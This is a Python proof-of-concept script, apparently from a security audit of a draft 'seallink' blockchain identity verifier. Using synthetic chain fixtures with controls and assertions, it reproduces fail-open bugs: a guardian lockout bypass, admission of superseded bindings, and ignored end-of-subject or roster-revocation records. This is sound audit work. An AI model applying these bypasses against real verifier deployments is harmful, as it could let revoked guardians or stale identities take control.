#!/usr/bin/env python3
"""
PoC 07 (HIGH H-05, H-06, & H-07):
  - H-05: Split-Brain & State-3 Lockout Bypass via Omitted `majority_disclosure` Under
          Sticky Adult `State 4` (`D19-DEC-3C`, `seallink_verifier.py:5437-5439, 5691-5713, 6569-6572`).
  - H-06: Origin Automaton Fail-Opens (`D19-DEC-2`):
      6A: `seen_binding_regs` hop cap returns `(None, False)` (inert) admitting superseded binding (`5916-5917`).
      6B: Missing `tx13` (`5990-5997`) or missing `offer_tx` (`6026-6045`) fails OPEN (admitting superseded `B_1`).
      6C: Unchecked Witness Profile `W` on `T_offer` (`6026-6031`) accepts legacy `script_sig_hex="deadbeef", witness=[]`.
      6D: `ChainView.is_txid_known_absent` ignores `txindex=False` and `absent_txids` vs `txs` contradiction (`1681, 5922`).
  - H-07: Historical `at_height` AND Live-Tip Fail-Open on Missing `rtx` / Missing `blocks[block_hash]`
          Across All 4 Origin Spines (status `SUBJECT_ENDED` `5337`, recovery `5587`, LIVE-TIP roster `7096`, `trace_slot` `7005`).

Exit 0 iff ALL exploits AND controls reproduce against unmodified draft.19 (fe8cc226).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def attack_h05_omitted_majority_disclosure_state3_lockout_splitbrain() -> None:
    """
    On the EXACT same chain:
      1. Human ward reaches majority at T (block 749000).
      2. At h=749010 (block_time > T), 0x0c proposes B_2 (`id/alice-adult`), maturing at 749154.
      3. At h=749050 (block_time > T), hostile former guardian broadcasts 0x10(id(B_2)) on B_1 (`id/child-leo`).
         Legally locked out by State-3 majority!
      4. At h=749200 > h_cancel, capacity/1 (`subject_new_owner_policy=K_sub`) + handover + self-update occur on B_1.
    - Verifier WITH `majority_disclosure`: rejects illegal 0x10 -> `(autonomous, id/alice-adult)`.
    - Verifier WITHOUT `majority_disclosure` (allowed by D19-DEC-3C): `_check_0x10_at_h:5694` fails OPEN
      (`locked_by_maj=False`), accepts illegal 0x10 cancel -> `(autonomous, id/child-leo)`!
    """
    fx = rm._build_base_origin_fixture()
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"], enforce_schemas=True, require_jsonschema=True)
    ob = copy.deepcopy(fx["origin_bundle"])
    ch = copy.deepcopy(fx["chain"])
    oid = fx["_origin_id"]
    op = ob["origin"]["payload"]
    maj_t = fx["_maj_unix"]
    b1 = ob["name_binding"]
    b1_name = b1["name"]
    b1_pol = b1["owner_policy"]
    b1_spk = bytes.fromhex(rm._spk_hex(b1_pol))

    # Build fresh adult binding B_2 (`id/alice-adult`) proposed via 0x0c at h=749010 (after majority T!)
    b2_own = rm._kp("h05-b2-adult-own")
    b2_pol = {"kind": "key", "pk": b2_own["comp"]}
    b2_spk = bytes.fromhex(rm._spk_hex(b2_pol))
    b2_gr = rm._kp("h05-b2-adult-gr")
    b2_reg_tx = _h32("h05-b2-reg")
    b2_name = "id/alice-adult"
    b2_upd_tx = _h32("h05-b2-upd")
    rec_seal = op["name_recovery"]["recovery_seal"]
    rec_pol = rec_seal["script_policy"]
    rec_spk = rm._spk_hex(rec_pol)
    b2 = {
        "binding_mode": "recovery", "genesis": GENESIS_MAIN, "name": b2_name,
        "network": "main", "next_recovery_policy": rec_pol, "next_recovery_vout": 1,
        "origin_id": oid, "owner_policy": b2_pol,
        "registration": {"txid": b2_reg_tx, "vout": 0}, "seq": 2,
        "supersedes_binding_id": sl.object_id(b1),
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2)
    b2_ca = sl.content_addr(b2)
    val_b2 = sl.jcs_encode({"link": {"grant": b2_gr["xonly"], "origin": oid}})
    ch["names"][b2_name] = {
        "registration": {"txid": b2_reg_tx, "vout": 0},
        "updates": [
            {"confirmed_height": 749005, "firstupdate_self_funded": True, "op": "NAME_FIRSTUPDATE",
             "output_script_hex": sl.encode_name_output("NAME_FIRSTUPDATE", b2_spk, name=b2_name.encode(), rand=b"\x33" * 20, value=val_b2).hex(),
             "owner_policy": b2_pol, "txid": b2_reg_tx, "vout": 0},
            {"confirmed_height": 749155, "op": "NAME_UPDATE",
             "output_script_hex": sl.encode_name_output("NAME_UPDATE", b2_spk, name=b2_name.encode(), value=val_b2).hex(),
             "owner_policy": b2_pol, "prev_input": {"sighash_bytes": [1], "txid": b2_reg_tx, "vout": 0, "witness_policy": b2_pol},
             "txid": b2_upd_tx, "vout": 0},
        ],
    }
    ch["txs"][b2_reg_tx] = {"confirmed_height": 749005, "outputs": {}}
    ch["txs"][b2_upd_tx] = {"confirmed_height": 749155, "outputs": {}}

    # Spend recovery_seal with 0x0c proposing B_2 at h=749010 (delay=144 -> matures 749154)
    tx_0c = _h32("h05-tx-0c")
    f_0c = sl.encode_opreturn(0x0C, b2_ca).hex()
    ch["txs"][rec_seal["txid"]]["outputs"][str(rec_seal["vout"])]["spent_by_txid"] = tx_0c
    ch["txs"][tx_0c] = {
        "confirmed_height": 749010,
        "inputs": [rm.make_policy_input(rec_seal["txid"], rec_seal["vout"], rec_pol)],
        "opreturn_hex": f_0c,
        "outputs": {"0": {"script_pubkey_hex": f_0c, "value_sat": 0}, "1": {"script_pubkey_hex": rec_spk, "value_sat": 1000}},
    }

    # Hostile former guardian broadcasts 0x10(b2_id) on B_1 at h=749050 (AFTER majority T!)
    u_b1_last = ch["names"][b1_name]["updates"][-1]
    tx_0x10 = _h32("h05-tx-0x10-illegal")
    f_10 = sl.encode_opreturn(0x10, b2_id).hex()
    ch["names"][b1_name]["updates"].append({
        "confirmed_height": 749050, "op": "NAME_UPDATE", "opreturn_hex": f_10,
        "output_script_hex": u_b1_last["output_script_hex"], "owner_policy": b1_pol,
        "prev_input": {"sighash_bytes": [1], "txid": u_b1_last["txid"], "vout": 0, "witness_policy": b1_pol},
        "txid": tx_0x10, "vout": 0,
    })
    ch["txs"][tx_0x10] = {"confirmed_height": 749050, "opreturn_hex": f_10, "outputs": {}}

    # At h=749200 > 749050, capacity/1 + handover on B_1 to fresh subject key K_sub!
    k_sub_kp = rm._kp("h05-subject-new-pol")
    k_sub_pol = {"kind": "key", "pk": k_sub_kp["comp"]}
    k_sub_spk = bytes.fromhex(rm._spk_hex(k_sub_pol))
    ss = op["status_seal"]
    cap_rec = sl.sign_envelope({
        "basis_sha256": _h32("h05-cap-basis"), "genesis": GENESIS_MAIN, "issued_at": maj_t + 200,
        "issuer": op["issuer"], "network": "main",
        "next_status_policy": ss["script_policy"], "next_status_vout": 1,
        "origin_id": oid,
        "status_prev_outpoint": {"txid": ss["txid"], "vout": ss["vout"]},
        "subject_new_owner_policy": k_sub_pol, "type": "seallink-capacity/1",
    }, [fx["_keys"]["reg_cred"]["sk"]])
    tx_cap = _h32("h05-tx-cap")
    f_cap = sl.encode_opreturn(0x09, sl.content_addr(cap_rec)).hex()
    ch["txs"][ss["txid"]]["outputs"][str(ss["vout"])]["spent_by_txid"] = tx_cap
    ch["txs"][tx_cap] = {
        "confirmed_height": 749200,
        "inputs": [rm.make_policy_input(ss["txid"], ss["vout"], ss["script_policy"])],
        "opreturn_hex": f_cap,
        "outputs": {
            "0": {"script_pubkey_hex": f_cap, "value_sat": 0},
            "1": {"script_pubkey_hex": rm._spk_hex(ss["script_policy"]), "value_sat": 1000},
        },
    }
    # Handover B_1 from b1_pol -> k_sub_pol at 749201, self-update at 749202!
    tx_ho = _h32("h05-b1-ho")
    tx_self = _h32("h05-b1-self")
    val_b1 = sl.jcs_encode({"link": {"grant": fx["_keys"]["ward_gr"]["xonly"], "origin": oid}})
    ch["names"][b1_name]["updates"].extend([
        {"confirmed_height": 749201, "op": "NAME_UPDATE",
         "output_script_hex": sl.encode_name_output("NAME_UPDATE", k_sub_spk, name=b1_name.encode(), value=val_b1).hex(),
         "owner_policy": k_sub_pol, "prev_input": {"sighash_bytes": [1], "txid": tx_0x10, "vout": 0, "witness_policy": b1_pol},
         "txid": tx_ho, "vout": 0},
        {"confirmed_height": 749202, "op": "NAME_UPDATE",
         "output_script_hex": sl.encode_name_output("NAME_UPDATE", k_sub_spk, name=b1_name.encode(), value=val_b1).hex(),
         "owner_policy": k_sub_pol, "prev_input": {"sighash_bytes": [1], "txid": tx_ho, "vout": 0, "witness_policy": k_sub_pol},
         "txid": tx_self, "vout": 0},
    ])
    ch["txs"][tx_ho] = {"confirmed_height": 749201, "outputs": {}}
    ch["txs"][tx_self] = {"confirmed_height": 749202, "outputs": {}}

    # Ensure block_times place majority T BEFORE 749010 & 749050!
    ch["block_times"] = {str(h): maj_t + (h - 749000) * 60 for h in range(748990, 749310)}
    ch["now"] = maj_t + 50000
    ch["tip_median_time_past"] = maj_t + 40000
    ch["credible_utc_interval"] = [maj_t + 49900, maj_t + 50100]
    rm.sync_chain_tip(ch, 749300)
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    ob["capacity_record"] = cap_rec
    ob["recovery_bindings"] = [b2]
    # Verifier A: WITH majority_disclosure -> illegal 0x10 rejected -> autonomous id/alice-adult!
    st_with, err_with = v.verify_origin_and_status(ob, chv)

    # Verifier B: WITHOUT majority_disclosure (permitted under D19-DEC-3C sticky State-4!) ->
    # `_check_0x10_at_h:5694` fails OPEN (`locked_by_maj=False`), accepts illegal 0x10 -> autonomous id/child-leo!
    ob_no_maj = copy.deepcopy(ob)
    ob_no_maj.pop("opened_majority_unix", None)
    ob_no_maj.pop("majority_salt_hex", None)
    st_without, err_without = v.verify_origin_and_status(ob_no_maj, chv)

    print("[H-05 - D19-DEC-3C Omitted majority_disclosure State-3 Lockout Split-Brain]")
    print(f"  Verifier A (WITH majority_disclosure):    err={err_with}, cap={st_with['capacity']}, active={st_with['effective_binding']['name']}")
    print(f"  Verifier B (WITHOUT majority_disclosure): err={err_without}, cap={st_without['capacity']}, active={st_without['effective_binding']['name']}")

    assert err_with is None and st_with["capacity"] == "autonomous" and st_with["effective_binding"]["name"] == b2_name
    assert err_without is None and st_without["capacity"] == "autonomous" and st_without["effective_binding"]["name"] == b1_name


def attack_h06_origin_0x13_failopens_and_profile_w_offer() -> None:
    fx = bd11._build_autonomous_origin_rebind_fixture("h06-reb", recovery_mode="none", h_act=749744, tip_h=749800)
    v_def = sv.Tier1Verifier(trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"], enforce_schemas=True, require_jsonschema=True)
    ob = copy.deepcopy(fx["origin_bundle"])
    ch = copy.deepcopy(fx["chain"])
    rm.normalize_chain_fixture(ch)

    # Control: default verifier promotes B_2 (`id/alice-v2`)!
    st_ctrl, err_ctrl = v_def.verify_origin_and_status(ob, sv.ChainView(ch))
    assert err_ctrl is None and st_ctrl["effective_binding"]["name"] == "id/alice-v2"

    # 6A: seen_binding_regs hop cap returns (None, False) (inert) instead of ORIGIN_STATUS_INCOMPLETE!
    # Build a 2-hop chain B_1 -> B_2 -> B_3 and test max_automaton_steps=2 vs default!
    # Even simpler: with max_automaton_steps=2 on B_1 -> B_2 -> B_3: after B_1 and B_2 are in seen_binding_regs (len==2),
    # B_2 -> B_3 hits `len(seen_binding_regs) >= 2` -> returns (None, False) -> admits superseded B_2!
    b2_name = "id/alice-v2"
    b2_pol = fx["_b2_pol"]
    b2_spk = bytes.fromhex(rm._spk_hex(b2_pol))
    b3_kp = rm._kp("h06-b3-own")
    b3_pol = {"kind": "key", "pk": b3_kp["comp"]}
    b3_spk = bytes.fromhex(rm._spk_hex(b3_pol))
    b3_reg_tx = _h32("h06-b3-reg")
    b3_offer_tx = _h32("h06-b3-offer")
    b3_13_tx = _h32("h06-b3-0x13")
    b3_act_tx = _h32("h06-b3-act")
    b3_name = "id/alice-v3"
    b3 = {
        "binding_mode": "voluntary", "consent_outpoint": {"txid": b3_offer_tx, "vout": 1},
        "delay_blocks": 144, "genesis": GENESIS_MAIN, "name": b3_name,
        "network": "main", "origin_id": fx["_oid"], "owner_policy": b3_pol,
        "registration": {"txid": b3_reg_tx, "vout": 0}, "seq": 3,
        "supersedes_binding_id": sl.object_id(fx["_b2"]),
        "type": "seallink-name-binding/1",
    }
    ch_2h = copy.deepcopy(ch)
    ch_2h["names"][b3_name] = {
        "registration": {"txid": b3_reg_tx, "vout": 0},
        "updates": [
            {"confirmed_height": 749750, "firstupdate_self_funded": True, "op": "NAME_FIRSTUPDATE",
             "output_script_hex": sl.encode_name_output("NAME_FIRSTUPDATE", b3_spk, name=b3_name.encode(), rand=b"\x44" * 20, value=b"{}").hex(),
             "owner_policy": b3_pol, "txid": b3_reg_tx, "vout": 0},
            {"confirmed_height": 749760, "op": "NAME_UPDATE",
             "output_script_hex": sl.encode_name_output("NAME_UPDATE", b3_spk, name=b3_name.encode(), value=b"{}").hex(),
             "owner_policy": b3_pol, "prev_input": {"sighash_bytes": [1], "txid": b3_reg_tx, "vout": 0, "witness_policy": b3_pol},
             "txid": b3_offer_tx, "vout": 0},
            {"confirmed_height": 749950, "op": "NAME_UPDATE",
             "output_script_hex": sl.encode_name_output("NAME_UPDATE", b3_spk, name=b3_name.encode(), value=sl.jcs_encode({"link": {"origin": fx["_oid"]}})).hex(),
             "owner_policy": b3_pol, "prev_input": {"sighash_bytes": [1], "txid": b3_offer_tx, "vout": 0, "witness_policy": b3_pol},
             "txid": b3_act_tx, "vout": 0},
        ],
    }
    ch_2h["txs"][b3_reg_tx] = {"confirmed_height": 749750, "outputs": {}}
    ch_2h["txs"][b3_offer_tx] = {
        "confirmed_height": 749760,
        "inputs": [rm.make_policy_input(b3_reg_tx, 0, b3_pol)],
        "outputs": {
            "0": {"script_pubkey_hex": ch_2h["names"][b3_name]["updates"][1]["output_script_hex"], "value_sat": 1000},
            "1": {"script_pubkey_hex": rm._spk_hex(b3_pol), "spent_by_txid": b3_13_tx, "value_sat": 1000},
        },
    }
    ch_2h["txs"][b3_act_tx] = {"confirmed_height": 749950, "outputs": {}}
    op_13_b3 = sl.encode_opreturn(0x13, sl.content_addr(b3), b2_reg_txid_hex=b3_reg_tx, b2_reg_vout=0, delay_blocks=144).hex()
    u_b2_last = ch_2h["names"][b2_name]["updates"][-1]
    ch_2h["names"][b2_name]["updates"].append({
        "confirmed_height": 749800, "op": "NAME_UPDATE", "opreturn_hex": op_13_b3,
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", b2_spk, name=b2_name.encode(), value=b"{}").hex(),
        "owner_policy": b2_pol, "prev_input": {"sighash_bytes": [1], "txid": u_b2_last["txid"], "vout": 0, "witness_policy": b2_pol},
        "txid": b3_13_tx, "vout": 0,
    })
    ch_2h["txs"][b3_13_tx] = {
        "confirmed_height": 749800,
        "inputs": [rm.make_policy_input(u_b2_last["txid"], 0, b2_pol), rm.make_policy_input(b3_offer_tx, 1, b3_pol)],
        "opreturn_hex": op_13_b3,
        "outputs": {"0": {"script_pubkey_hex": ch_2h["names"][b2_name]["updates"][-1]["output_script_hex"], "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch_2h, 749980)
    rm.normalize_chain_fixture(ch_2h)
    ob_2h = copy.deepcopy(ob)
    ob_2h["voluntary_rebind_bindings"] = [fx["_b2"], b3]
    st_2h_def, err_2h_def = v_def.verify_origin_and_status(ob_2h, sv.ChainView(ch_2h))
    v_cap2 = sv.Tier1Verifier(trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"], max_automaton_steps=2, enforce_schemas=True, require_jsonschema=True)
    st_2h_cap2, err_2h_cap2 = v_cap2.verify_origin_and_status(ob_2h, sv.ChainView(ch_2h))

    # 6B: Missing tx13 OR missing T_offer in chain.txs fails OPEN (admitting superseded B_1 id/alice-v1)!
    ch_no_tx13 = copy.deepcopy(ch)
    ch_no_tx13["txs"].pop(fx["_t_rebind_txid"])
    st_no_tx13, err_no_tx13 = v_def.verify_origin_and_status(ob, sv.ChainView(ch_no_tx13))

    ch_no_offer = copy.deepcopy(ch)
    ch_no_offer["txs"].pop(fx["_t_offer_txid"])
    st_no_offer, err_no_offer = v_def.verify_origin_and_status(ob, sv.ChainView(ch_no_offer))

    # 6C: Legacy non-Profile-W T_offer (script_sig_hex="deadbeef", witness=[]) accepted!
    ch_leg_offer = copy.deepcopy(ch)
    ch_leg_offer["txs"][fx["_t_offer_txid"]]["inputs"] = [{
        "prev_txid": _h32("h06-leg-prev"), "prev_vout": 0, "script_sig_hex": "deadbeef", "witness": [],
    }]
    st_leg_offer, err_leg_offer = v_def.verify_origin_and_status(ob, sv.ChainView(ch_leg_offer))

    # 6D: absent_txids contradicts chain.txs AND ignores txindex=False -> treats valid 0x13 as inert (admits superseded B_1)!
    b2_reg_id = fx["_b2"]["registration"]["txid"]
    # Control: when b2_name & b2_reg_tx are absent from ChainView without absent_txids, verifier fails closed ORIGIN_STATUS_INCOMPLETE!
    ch_abs_ctrl = copy.deepcopy(ch)
    ch_abs_ctrl["names"].pop("id/alice-v2", None)
    ch_abs_ctrl.get("name_registrations", {}).pop("id/alice-v2", None)
    ch_abs_ctrl["txs"].pop(b2_reg_id, None)
    _, err_abs_ctrl = v_def.verify_origin_and_status(ob, sv.ChainView(ch_abs_ctrl))
    # EXPLOIT 6D-1: with txindex=False AND absent_txids=[b2_reg_id], verifier trusts absent_txids -> admits superseded B_1!
    ch_abs = copy.deepcopy(ch_abs_ctrl)
    ch_abs["txindex"] = False
    ch_abs["absent_txids"] = [b2_reg_id]
    st_abs, err_abs = v_def.verify_origin_and_status(ob, sv.ChainView(ch_abs))
    # EXPLOIT 6D-2: ChainView.is_txid_known_absent returns True even when b2_reg_id IS PRESENT in chain.txs!
    ch_contradict = copy.deepcopy(ch)
    ch_contradict["absent_txids"] = [b2_reg_id]
    contradict_true = sv.ChainView(ch_contradict).is_txid_known_absent(b2_reg_id)

    print("[H-06 - Origin 0x13 Fail-Opens: Hop Cap, Missing tx13/T_offer, Non-Profile-W T_offer, & absent_txids]")
    print(f"  6A Hop cap split-brain:         default={st_2h_def['effective_binding']['name']} vs max_steps=2 -> {st_2h_cap2['effective_binding']['name']} (superseded!)")
    print(f"  6B Missing tx13 / offer_tx:     no_tx13={st_no_tx13['effective_binding']['name']}, no_offer={st_no_offer['effective_binding']['name']} (superseded B_1!)")
    print(f"  6C Legacy non-Profile-W T_offer: err={err_leg_offer}, active={st_leg_offer['effective_binding']['name']}")
    print(f"  6D absent_txids w/ txindex=False: ctrl={err_abs_ctrl} vs exp err={err_abs}, active={st_abs['effective_binding']['name']} (contradict_in_txs={contradict_true}!)")

    assert err_2h_def is None and st_2h_def["effective_binding"]["name"] == b3_name
    assert err_2h_cap2 is None and st_2h_cap2["effective_binding"]["name"] == b2_name
    assert err_no_tx13 is None and st_no_tx13["effective_binding"]["name"] == "id/alice-v1"
    assert err_no_offer is None and st_no_offer["effective_binding"]["name"] == "id/alice-v1"
    assert err_leg_offer is None and st_leg_offer["effective_binding"]["name"] == "id/alice-v2"
    assert err_abs_ctrl == "ORIGIN_STATUS_INCOMPLETE"
    assert err_abs is None and st_abs["effective_binding"]["name"] == "id/alice-v1" and contradict_true is True


def attack_h07_missing_blocks_bh_failopen_historical_and_live_roster() -> None:
    """
    Missing `blocks[block_hash]` fails OPEN on:
      - Historical `at_height`: silently ignores confirmed `SUBJECT_ENDED` (status spine L5337)
      - LIVE TIP (`at_height=None`): silently ignores confirmed `0x0f` roster transition (L7096),
        keeping revoked Revision 1 roster active!
    """
    fx = rm._build_base_origin_fixture()
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"], enforce_schemas=True, require_jsonschema=True)
    ob = copy.deepcopy(fx["origin_bundle"])
    ch = copy.deepcopy(fx["chain"])
    oid = fx["_origin_id"]
    op = ob["origin"]["payload"]
    ss = op["status_seal"]

    # 7A: Confirmed SUBJECT_ENDED at h=749050, queried historically at at_height=749100 with blocks[bh_end] omitted!
    end_rec = sl.sign_envelope({
        "basis_sha256": _h32("h07-end-basis"), "genesis": GENESIS_MAIN, "issued_at": 1795220000,
        "issuer": op["issuer"], "network": "main", "origin_id": oid,
        "reason": "dematerialization", "status_prev_outpoint": {"txid": ss["txid"], "vout": ss["vout"]},
        "type": "seallink-end/1",
    }, [fx["_keys"]["reg_cred"]["sk"]])
    end_tx = _h32("h07-end-tx")
    f_end = sl.encode_opreturn(0x09, sl.content_addr(end_rec)).hex()
    ch_7a = copy.deepcopy(ch)
    ch_7a["txs"][ss["txid"]]["outputs"][str(ss["vout"])]["spent_by_txid"] = end_tx
    ch_7a["txs"][end_tx] = {
        "confirmed_height": 749050,
        "inputs": [rm.make_policy_input(ss["txid"], ss["vout"], ss["script_policy"])],
        "opreturn_hex": f_end,
        "outputs": {"0": {"script_pubkey_hex": f_end, "value_sat": 0}},
    }
    rm.sync_chain_tip(ch_7a, 749200)
    rm.normalize_chain_fixture(ch_7a)
    ob_7a = copy.deepcopy(ob)
    ob_7a["end_record"] = end_rec
    # Control: with blocks[bh_end] present, at_height=749100 returns SUBJECT_ENDED!
    _, err_7a_ctrl = v.verify_origin_and_status(ob_7a, sv.ChainView(ch_7a), at_height=749100)
    # EXPLOIT 7A: drop blocks[bh_end] -> historical at_height=749100 ignores SUBJECT_ENDED and returns ward!
    ch_7a_drop = copy.deepcopy(ch_7a)
    ch_7a_drop["blocks"].pop(ch_7a_drop["txs"][end_tx]["block_hash"])
    st_7a_exp, err_7a_exp = v.verify_origin_and_status(ob_7a, sv.ChainView(ch_7a_drop), at_height=749100)

    # 7B: LIVE TIP (`at_height=None`) confirmed 0x0f Rev 2 roster transition with missing blocks[bh_rost] ->
    # silently ignored, keeping revoked Rev 1 roster active!
    gp = op["guardian_policy"]
    rost_seal = gp["roster_seal"]
    rost_pol = rost_seal["script_policy"]
    gr1 = ob["guardian_records"][0]
    st0_7b, _ = v.verify_origin_and_status(ob, sv.ChainView(ch))
    aop1_7b = st0_7b["slots"][1]["active_outpoint"]
    rost2_tx = _h32("h07-rost2-tx")
    rost2_env = sl.sign_envelope({
        "arbiter_pk": gp["arbiter_pk"], "challenger_pk": gp["challenger_pk"], "disposer_pk": gp["disposer_pk"],
        "effective_delay_blocks": 144, "genesis": GENESIS_MAIN, "issuer": op["issuer"], "network": "main",
        "next_roster_policy": rost_pol, "next_roster_vout": 1, "origin_id": oid,
        "prev_revision": 1, "prev_roster_outpoint": {"txid": rost_seal["txid"], "vout": rost_seal["vout"]},
        "quorums": {k: {**val, "min": 1} for k, val in gp["quorums"].items()}, "revision": 2, "revision_size": 1,
        "slots": [{"action": "retain_active", "active_outpoint": aop1_7b, "guardian_id": sl.object_id(gr1["payload"]), "slot": 1}],
        "type": "seallink-guardian-roster/1",
    }, [fx["_keys"]["reg_cred"]["sk"]])
    f_0f = sl.encode_opreturn(0x0F, sl.content_addr(rost2_env)).hex()
    ch_7b = copy.deepcopy(ch)
    ch_7b["txs"][rost_seal["txid"]]["outputs"][str(rost_seal["vout"])]["spent_by_txid"] = rost2_tx
    ch_7b["txs"][rost2_tx] = {
        "confirmed_height": 749050,
        "inputs": [rm.make_policy_input(rost_seal["txid"], rost_seal["vout"], rost_pol)],
        "opreturn_hex": f_0f,
        "outputs": {"0": {"script_pubkey_hex": f_0f, "value_sat": 0}, "1": {"script_pubkey_hex": rm._spk_hex(rost_pol), "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch_7b, 749300)
    rm.normalize_chain_fixture(ch_7b)
    ob_7b = copy.deepcopy(ob)
    ob_7b["roster_records"] = [rost2_env]
    st_7b_ctrl, err_7b_ctrl = v.verify_origin_and_status(ob_7b, sv.ChainView(ch_7b))
    # EXPLOIT 7B: omit blocks[bh_rost] at LIVE TIP -> silently reverts to revoked Rev 1 (2 slots)!
    ch_7b_drop = copy.deepcopy(ch_7b)
    ch_7b_drop["blocks"].pop(ch_7b_drop["txs"][rost2_tx]["block_hash"])
    st_7b_exp, err_7b_exp = v.verify_origin_and_status(ob_7b, sv.ChainView(ch_7b_drop))

    print("[H-07 - Missing blocks[bh] Fail-Open on Historical SUBJECT_ENDED & LIVE-TIP 0x0f Roster]")
    print(f"  7A Control (blocks[bh_end] present):           err={err_7a_ctrl}")
    print(f"  7A EXPLOIT (blocks[bh_end] omitted, at_h):     err={err_7a_exp}, capacity={st_7a_exp['capacity']} (SUBJECT_ENDED IGNORED!)")
    print(f"  7B Control (blocks[bh_rost] present, LIVE):    rev={st_7b_ctrl['roster']['revision']}, slots={list(st_7b_ctrl['slots'].keys())}")
    print(f"  7B EXPLOIT (blocks[bh_rost] omitted, LIVE!):   err={err_7b_exp}, rev={st_7b_exp['roster']['revision']}, slots={list(st_7b_exp['slots'].keys())} (REVOKED REV 1 ACTIVE!)")

    assert err_7a_ctrl == "SUBJECT_ENDED" and err_7a_exp is None and st_7a_exp["capacity"] == "ward"
    assert err_7b_ctrl is None and st_7b_ctrl["roster"]["revision"] == 2
    assert err_7b_exp is None and st_7b_exp["roster"]["revision"] == 1 and 2 in st_7b_exp["slots"]


if __name__ == "__main__":
    attack_h05_omitted_majority_disclosure_state3_lockout_splitbrain()
    attack_h06_origin_0x13_failopens_and_profile_w_offer()
    attack_h07_missing_blocks_bh_failopen_historical_and_live_roster()
    print("POC_07_REPRODUCED_OK")
